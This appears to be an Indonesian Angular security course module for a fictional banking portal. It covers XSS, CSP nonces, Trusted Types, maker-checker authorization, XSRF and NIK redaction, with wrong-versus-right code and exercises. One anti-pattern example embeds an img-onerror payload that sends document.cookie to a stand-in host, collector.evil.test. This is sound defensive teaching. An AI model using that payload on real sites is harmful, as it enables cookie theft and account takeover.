- **Rotasi `CSP_NONCE` dinamis:** Jangan pernah menyalin nilai placeholder seperti `'fincore-m14-nonce'` ke environment staging atau production. Nginx/BFF harus menyuntikkan nonce acak baru per-response HTML sekaligus menempatkannya pada atribut elemen root atau tag `<meta>` yang dibaca sebelum `bootstrapApplication`.
- **CI security gate otomatis:** Jalankan pencarian aturan lint/SAST yang langsung menggagalkan build apabila ditemukan pemakaian `bypassSecurityTrustHtml`, `innerHTML` langsung, atau `'unsafe-inline'` pada konfigurasi header CSP.
- **Pengujian E2E pelanggaran CSP dan Trusted Types:** Pada pipeline [Playwright](../../../05-lampiran/glosarium.md#playwright), pantau event `page.on('console')` dan `securitypolicyviolation` agar regresi Trusted Types langsung terdeteksi sebelum di-deploy ke `portal.fincore.test`.
- **Pisahkan logika murni keamanan:** Ikuti pola di `solusi/latihan-1..4/` yang memisahkan evaluator kebijakan, pembentuk CSP, validator XSRF, dan redactor PII sebagai fungsi murni TypeScript strict (`strict: true`, `strictTemplates: true`) agar dapat diuji instan dalam milidetik oleh [Vitest](../../../05-lampiran/glosarium.md#vitest).

---

## Kesalahan umum (anti-pattern)

> [!WARNING]
> **Jebakan:** Menganggap tombol yang disembunyikan `fcRequireRole`, nilai NIK yang di-mask di template, atau array Signal di `PiiAuditService` sudah cukup untuk mengamankan aplikasi perbankan. Penyerang atau pengguna internal berniat buruk tidak terikat pada UI Angular; mereka berkomunikasi langsung dengan API HTTP melalui DevTools, `curl`, atau script otomatis.

### 1. Membobol auto-escaping dengan `bypassSecurityTrustHtml`

**Kode salah:**

```typescript
// ANTI-PATTERN: Data bebas nasabah langsung melewati sanitasi Angular
@Component({
  selector: 'fc-note-legacy',
  template: `<div [innerHTML]="trustedNote"></div>`,
})
export class LegacyNoteComponent {
  private readonly sanitizer = inject(DomSanitizer);
  trustedNote = this.sanitizer.bypassSecurityTrustHtml(
    '<img src="x" onerror="fetch(\'https://collector.evil.test?c=\'+document.cookie)">'
  );
}
```

**Akibatnya:** Angular mematikan seluruh mekanisme perlindungan HTML untuk string tersebut. Begitu checker membuka detail transaksi, payload `onerror` langsung dieksekusi di konteks origin `portal.fincore.test`, membuka jalan bagi pengambilalihan aksi atas nama checker atau eksfiltrasi data nasabah yang sedang terbuka di layar.

**Kode benar:**

```typescript
// AMAN: Gunakan interpolasi teks biasa agar Angular meng-escape seluruh markup
@Component({
  selector: 'fc-note-safe',
  changeDetection: ChangeDetectionStrategy.OnPush,
  template: `<p data-testid="safe-note">{{ untrustedNote() }}</p>`,
})
export class SafeNoteComponent {
  readonly untrustedNote = input.required<string>();
}
```

### 2. Mengandalkan RBAC saja tanpa pemeriksaan ABAC `BR-01`

**Kode salah:**

```typescript
// ANTI-PATTERN: Hanya memeriksa peran statis, melupakan makerId dan branchCode
canApprove(actor: PortalActor): boolean {
  return actor.role === 'CHECKER';
}
```

**Akibatnya:** Jika seorang pengguna dengan peran `CHECKER` membuat transaksi atas namanya sendiri (`makerId === actor.userId`) atau mengakses ID transaksi cabang lain melalui URL parameter, ia tetap lolos persetujuan. Ini langsung melanggar pengendalian internal dual control (`BR-01`) dan menciptakan temuan audit kepatuhan berat pada sistem perbankan.

**Kode benar:**

```typescript
// AMAN: Periksa peran, larangan self-approval, dan kecocokan cabang (lalu ulangi di server)
canApproveTransfer(actor: PortalActor, tx: PendingTx): boolean {
  return (
    actor.role === 'CHECKER' &&
    actor.userId !== tx.makerId &&
    actor.branchCode === tx.branchCode
  );
}
```

### 3. Menggabungkan `'unsafe-inline'` di CSP dan hardcode `CSP_NONCE`

**Kode salah:**

```typescript
// ANTI-PATTERN: Melumpuhkan CSP dengan unsafe-inline dan meninggalkan nonce statis di production
export const badCsp = "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'";
```

**Akibatnya:** Menambahkan `'unsafe-inline'` pada `script-src` membuat seluruh kebijakan CSP kehilangan taringnya terhadap serangan inline script XSS. Di sisi lain, memakai nonce statis yang sama untuk setiap pengguna memungkinkan penyerang menebak atau menyalin nilai nonce tersebut ke payload injeksinya.

**Kode benar:**

```typescript
// AMAN: Gunakan nonce acak per-request dari server dan aktifkan Trusted Types
export function buildProductionCsp(perRequestNonce: string): string {
  return [
    "default-src 'self'",
    `script-src 'self' 'nonce-${perRequestNonce}'`,
    `style-src 'self' 'nonce-${perRequestNonce}'`,
    "object-src 'none'",
    "base-uri 'self'",
    "require-trusted-types-for 'script'",
    'trusted-types angular',
  ].join('; ');
}
```

### 4. Membocorkan NIK mentah di `ErrorHandler` atau log audit tanpa sanitasi

**Kode salah:**

```typescript
// ANTI-PATTERN: Mengirim pesan error mentah berisi NIK & menerima alasan berisi CRLF
@Injectable()
export class LeakyErrorHandler implements ErrorHandler {
  handleError(error: Error): void {
    console.error('[FINCORE-ERROR]', error.message);
  }
}
```

**Akibatnya:** Jika pesan error berasal dari validasi KYC (`Gagal verifikasi NIK 3171000000000001`), angka identitas sensitif langsung mengalir ke console browser, log agregator, maupun sistem alerting yang diakses lebih banyak engineer dibanding operator resmi. Lebih buruk lagi, alasan audit yang tidak dibersihkan dari `\r\n` atau `\u0000` memungkinkan injeksi baris log palsu.

**Kode benar:**

```typescript
// AMAN: Redaksi NIK 16 digit sebelum error dicatat dan bersihkan karakter kontrol alasan
@Injectable()
export class SafeErrorHandler implements ErrorHandler {
  handleError(error: unknown): void {
    const raw = error instanceof Error ? error.message : String(error);
    const safeMessage = raw.replace(/\b(\d{4})\d{8}(\d{4})\b/g, '$1********$2');
    console.error('[FINCORE-ERROR]', safeMessage);
  }
}
```

---

## Di dunia nyata

Bayangkan skenario audit tahunan pada operasional **FinCore Portal** (`portal.fincore.test`) yang menangani ribuan transaksi kliring dan pembukaan CIF per hari. Dalam satu insiden simulasi penetrasi internal (red team), ditemukan tiga rantai risiko yang saling memperparah.

Pertama, formulir catatan mutasi nasabah di modul back-office lama memakai tampilan rich-text dengan `bypassSecurityTrustHtml` agar supervisor mudah membaca penekanan huruf tebal. Tim red team berhasil menyisipkan payload script pendek di kolom keterangan transfer bernilai `Rp250.000.000`. Karena CSP saat itu masih melonggarkan `'unsafe-inline'` dan belum menerapkan Trusted Types, script berjalan di browser petugas checker saat membuka halaman antrean cabang `JKT-01`.

Kedua, di halaman detail nasabah, komponen legacy menampilkan 100 daftar NIK lengkap sekaligus dalam tabel tanpa masking default agar petugas "tidak perlu mengklik dua kali". Ketika terjadi kegagalan parsing respons API, `ErrorHandler` global mencetak seluruh baris objek respons ke sistem observability. Dalam beberapa jam saja, puluhan ribu NIK 16 digit berpotensi tersalin ke indeks log internal yang tidak dienkripsi seketat database core banking — pelanggaran nyata terhadap prinsip minimisasi dan pengendalian akses [UU 27/2022](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022).

Ketiga, pada salah satu microservice legacy yang masih mengizinkan request mutasi tanpa verifikasi double-submit `X-XSRF-TOKEN`, tidak ada jaminan kriptografis bahwa permintaan persetujuan berasal dari tab FinCore Portal yang sah. Setelah perbaikan arsitektur mengadopsi pola pada modul ini — interpolasi aman Angular, header CSP berbasis nonce per-request dengan `require-trusted-types-for 'script'`, `withXsrfConfiguration`, aturan maker-checker `BR-01` yang ditegakkan ulang di server, masking default NIK `BR-04` disertai audit trail append-only server-side, serta redaksi NIK di jalur error — dampak satu bug UI berhasil terisolasi sehingga tidak pernah berubah menjadi kebocoran massal maupun persetujuan transaksi tidak sah.

---

## Latihan

Seluruh latihan berada pada subfolder `./solusi/latihan-1/` hingga `./solusi/latihan-4/` lengkap dengan konfigurasi TypeScript 6 strict dan suite test [Vitest](../../../05-lampiran/glosarium.md#vitest) 5 mandiri. Kerjakan dari fungsi murni paling dasar menuju tantangan redaksi log.

1. **[Dasar] Evaluator Kebijakan RBAC + ABAC `BR-01` (`solusi/latihan-1/`):** Implementasikan fungsi `evaluateMakerCheckerPolicy(actor, tx)` di `src/policy.ts` yang mengembalikan `{ allowed: boolean; reason?: string }`. Pastikan penolakan membedakan alasan RBAC (bukan `CHECKER`), larangan self-approval (`BR-01`), dan ketidakcocokan kode cabang (ABAC).
   - *Kriteria selesai:* `pnpm run typecheck && pnpm test` di `solusi/latihan-1/` lulus 100%, termasuk skenario `CHECKER` berbeda cabang, `MAKER`, self-approval, dan `CHECKER` sah di cabang yang sama.

2. **[Menengah] Builder Header CSP & Trusted Types (`solusi/latihan-2/`):** Bangun fungsi `buildStrictCspHeader(nonce)` di `src/csp-header.ts` yang merangkai directive `default-src 'self'`, `script-src 'self' 'nonce-...'`, `style-src 'self' 'nonce-...'`, `object-src 'none'`, `base-uri 'self'`, `require-trusted-types-for 'script'`, dan `trusted-types angular` tanpa `'unsafe-inline'`.
   - *Kriteria selesai:* `pnpm run typecheck && pnpm test` di `solusi/latihan-2/` lulus 100%, output mengandung `'nonce-<nilai>'` serta `require-trusted-types-for 'script'`, dan tidak mengandung string `unsafe-inline`.

3. **[Menengah] Validator XSRF Double-Submit (`solusi/latihan-3/`):** Rancang fungsi `validateXsrfDoubleSubmit(method, cookieToken, headerToken)` di `src/xsrf-check.ts` yang meloloskan request baca `GET`, tetapi mewajibkan kedua token terisi, berpanjang minimal 16 karakter, dan identik untuk `POST`, `PUT`, serta `DELETE`.
   - *Kriteria selesai:* `pnpm run typecheck && pnpm test` di `solusi/latihan-3/` lulus 100% dan menolak kasus token kosong, terlalu pendek, maupun tidak cocok pada metode mutasi.

4. **[Tantangan] Redaksi PII NIK pada String Log `BR-04` (`solusi/latihan-4/`):** Implementasikan `redactNikInLog(message)` di `src/pii-redactor.ts` menggunakan ekspresi reguler yang menyensor setiap NIK 16 digit menjadi pola `4 digit awal + ******** + 4 digit akhir` sebelum pesan masuk ke console atau platform observability. Kembangkan juga uji tambahan untuk memastikan angka yang lebih pendek/panjang (misalnya ID transaksi atau nominal Rupiah) tidak salah tersensor.
   - *Kriteria selesai:* `pnpm run typecheck && pnpm test` di `solusi/latihan-4/` lulus 100%, pesan `'Gagal verifikasi NIK 3171000000000001'` berubah menjadi `'Gagal verifikasi NIK 3171********0001'`, dan `pwsh -NoProfile -File .\uji.ps1` di `kode/` melaporkan `SEMUA LULUS (7/7 pemeriksaan Modul 14 Angular).`.

---

## Ringkasan

- Otorisasi pada aplikasi perbankan harus menggabungkan **RBAC** (`role === 'CHECKER'`) dan **ABAC** (`actor.userId !== tx.makerId` dan `actor.branchCode === tx.branchCode`) untuk aturan `BR-01`; guard `CanMatchFn` dan directive `fcRequireRole` hanya menjaga UX di browser, sedangkan penegakan final wajib diulang di backend.
- Interpolasi Angular `{{ ... }}` adalah jalur rendering teks paling aman karena otomatis me-render input sebagai text node sehingga payload `<script>` tidak dieksekusi; hindari `bypassSecurityTrustHtml` pada input bebas.
- Token `CSP_NONCE` (di-generate ulang per-request oleh server di production) memungkinkan kebijakan CSP ketat tanpa `'unsafe-inline'`, dan directive `require-trusted-types-for 'script'` bersama `trusted-types angular` menutup injection sink DOM imperative.
- Konfigurasi `provideHttpClient(withFetch(), withXsrfConfiguration({ cookieName: 'XSRF-TOKEN', headerName: 'X-XSRF-TOKEN' }))` mengirim header anti-CSRF otomatis untuk request mutasi same-origin dan melengkapi cookie sesi `HttpOnly`, `Secure`, `SameSite`.
- `PiiAuditService` di `kode/src/app/core/pii-audit.service.ts` adalah **mock UI in-memory** (bukan audit trail production) yang mencontohkan masking NIK default, injeksi jam deterministik lewat token `PII_AUDIT_CLOCK`, field `recordedAtIso`, serta sanitasi karakter kontrol `/[\u0000-\u001F\u007F]/g` via `sanitizeReason` untuk mencegah log injection.
- Sesuai [UU 27/2022](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022) (UU PDP), frontend masking saja tidak otomatis memenuhi seluruh kewajiban hukum; otorisasi pengungkapan NIK dan persistensi audit trail append-only wajib ditegakkan server-side.
- Global `ErrorHandler` dan pipeline observability wajib me-redact NIK 16 digit sebelum log keluar dari perangkat petugas, sementara migrasi codebase legacy harus memprioritaskan penghapusan class interceptor XSRF manual, `bypassSecurityTrustHtml`, Karma/Jasmine, dan Protractor.

---

## Referensi resmi

- [Angular Docs: Security & XSS Prevention](https://angular.dev/best-practices/security)
- [Angular Docs: HttpClient XSRF Protection](https://angular.dev/guide/http/security)
- [OWASP Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN Web Docs: Content Security Policy (CSP) & Trusted Types](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [Undang-Undang Nomor 27 Tahun 2022 tentang Pelindungan Data Pribadi (JDIH BPK)](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022)
- [Vitest Documentation](https://vitest.dev/guide/)
- [Playwright Documentation](https://playwright.dev/docs/intro)

---

## Checkpoint capstone

- [x] Trusted Types aktif tanpa error console, masking NIK (`BR-04`), dan proteksi XSRF terpasang di [Capstone FinCore Portal Milestone M3](../../capstone-fincore-portal/README.md).
- [ ] Seluruh pemanggilan pengungkapan NIK penuh di [Capstone FinCore Portal Milestone M3](../../capstone-fincore-portal/README.md) telah diverifikasi terhubung ke endpoint backend berotorisasi dengan audit trail append-only dan header `Cache-Control: no-store`.
- [ ] Nonce CSP pada konfigurasi edge/reverse proxy `portal.fincore.test` di-generate ulang per-request (tidak memakai placeholder statis `'fincore-m14-nonce'`).

---

**Navigasi:** [← Modul 13: Autentikasi & Manajemen Sesi](../13-autentikasi-dan-manajemen-sesi-browser/README.md) · [Bagian III: Production-Ready](../README.md) · [Modul 15: Testing Piramida →](../15-testing-piramida-unit-komponen-dan-integrasi/README.md) · [Silabus](../../../SILABUS.md)
